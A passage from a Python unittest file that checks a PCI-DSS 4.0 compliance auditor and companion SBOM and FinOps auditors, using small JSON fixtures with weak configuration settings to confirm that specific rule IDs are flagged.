        doc = {"cardholderData": {"panEncryptedAtRest": True, "panEncryptionAlgorithm": "SHA-1"}}
        p = _write_temp(self.root, "sha1.json", json.dumps(doc))
        self.assertIn("PCI4-004", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_005_rotation_365_days_passes(self) -> None:
        doc = {"keyManagement": {"hsmBacked": True, "splitKnowledgeDualControl": True, "rotationDays": 365}}
        p = _write_temp(self.root, "kms_ok.json", json.dumps(doc))
        self.assertNotIn("PCI4-005", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_006_cbc_cipher_flagged(self) -> None:
        doc = {"transportSecurity": {"minTlsVersion": "TLS1.2", "ciphers": ["TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA"]}}
        p = _write_temp(self.root, "cbc.json", json.dumps(doc))
        self.assertIn("PCI4-006", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_007_expired_cert_count_flagged(self) -> None:
        doc = {"transportSecurity": {"minTlsVersion": "TLS1.3", "certificateInventoryMaintained": True, "selfSignedAllowed": False, "expiredCertCount": 2}}
        p = _write_temp(self.root, "exp.json", json.dumps(doc))
        self.assertIn("PCI4-007", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_008_unsafe_eval_csp_flagged(self) -> None:
        doc = {"paymentPage": {"scriptInventoryMaintained": True, "contentSecurityPolicy": "script-src 'self' 'unsafe-eval'", "scripts": []}}
        p = _write_temp(self.root, "eval.json", json.dumps(doc))
        self.assertIn("PCI4-008", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_009_waf_disabled_flagged(self) -> None:
        doc = {"paymentPage": {"contentSecurityPolicy": "default-src 'self'", "scripts": [], "waf": {"enabled": False, "mode": "block"}}}
        p = _write_temp(self.root, "waf_off.json", json.dumps(doc))
        self.assertIn("PCI4-009", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_011_missing_alphanumeric_complexity_flagged(self) -> None:
        doc = {"accessControl": {"passwordMinLength": 16, "passwordRequiresAlphaNumeric": False}}
        p = _write_temp(self.root, "pw2.json", json.dumps(doc))
        self.assertIn("PCI4-011", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_013_idle_timeout_16_minutes_flagged(self) -> None:
        doc = {"accessControl": {"maxInvalidLoginAttempts": 5, "lockoutDurationMinutes": 30, "idleSessionTimeoutMinutes": 16}}
        p = _write_temp(self.root, "idle.json", json.dumps(doc))
        self.assertIn("PCI4-013", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_014_audit_logging_disabled_flagged(self) -> None:
        doc = {"logging": {"auditLoggingEnabled": False, "retentionMonths": 12, "immediatelyAvailableMonths": 3}}
        p = _write_temp(self.root, "nolog.json", json.dumps(doc))
        self.assertIn("PCI4-014", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_018_missing_http_header_monitoring_flagged(self) -> None:
        doc = {"paymentPage": {"contentSecurityPolicy": "default-src 'self'", "scripts": [], "tamperDetection": {"enabled": True, "monitorsHttpHeaders": False, "checkIntervalDays": 1}}}
        p = _write_temp(self.root, "hdrs.json", json.dumps(doc))
        self.assertIn("PCI4-018", _rule_ids(pci_mod.audit_file(p)))

    def test_pci4_019_scope_validation_365d_passes(self) -> None:
        doc = {"governance": {"targetedRiskAnalysisDocumented": True, "daysSinceScopeValidation": 365}}
        p = _write_temp(self.root, "tra_ok.json", json.dumps(doc))
        self.assertNotIn("PCI4-019", _rule_ids(pci_mod.audit_file(p)))

    def test_directory_recursive_scan_across_all_three_auditors(self) -> None:
        _write_temp(self.root, "tree/a/Dockerfile", "FROM ubuntu:20.04\n")
        _write_temp(self.root, "tree/b/finops.json", json.dumps({"tags": {}}))
        _write_temp(self.root, "tree/c/pci.json", json.dumps({"cardholderData": {"storeCvvPostAuth": True}}))
        self.assertTrue(len(sbom_mod.audit_path(self.root / "tree")) >= 1)
        self.assertTrue(len(finops_mod.audit_path(self.root / "tree")) >= 1)
        self.assertTrue(len(pci_mod.audit_path(self.root / "tree")) >= 1)

    def test_findings_sorted_by_severity_descending(self) -> None:
        p = _write_temp(
            self.root,
            "sort.json",
            json.dumps(
                {
                    "logging": {"authenticatedNtpEnabled": False, "automatedLogReviewEnabled": False},
                    "cardholderData": {"storeCvvPostAuth": True},
                }
            ),
        )
        findings = pci_mod.audit_path(p)
        ranks = [pci_mod.SEVERITY_RANK[f.severity] for f in findings]
        self.assertEqual(ranks, sorted(ranks, reverse=True))

    def test_companion_sku_and_tool_id_constants(self) -> None:
        self.assertEqual((sbom_mod.SKU_ID, sbom_mod.TOOL_ID, sbom_mod.PRODUCT_NAME), ("LS-94", "tool_189", "ContainerImageSBOMGuard Pro"))
        self.assertEqual((finops_mod.SKU_ID, finops_mod.TOOL_ID, finops_mod.PRODUCT_NAME), ("LS-95", "tool_190", "CloudFinOpsWasteGuard Pro"))
        self.assertEqual((pci_mod.SKU_ID, pci_mod.TOOL_ID, pci_mod.PRODUCT_NAME), ("LS-96", "tool_191", "PCI-DSS 4.0 ComplianceGuard Pro"))


if __name__ == "__main__":
    unittest.main()
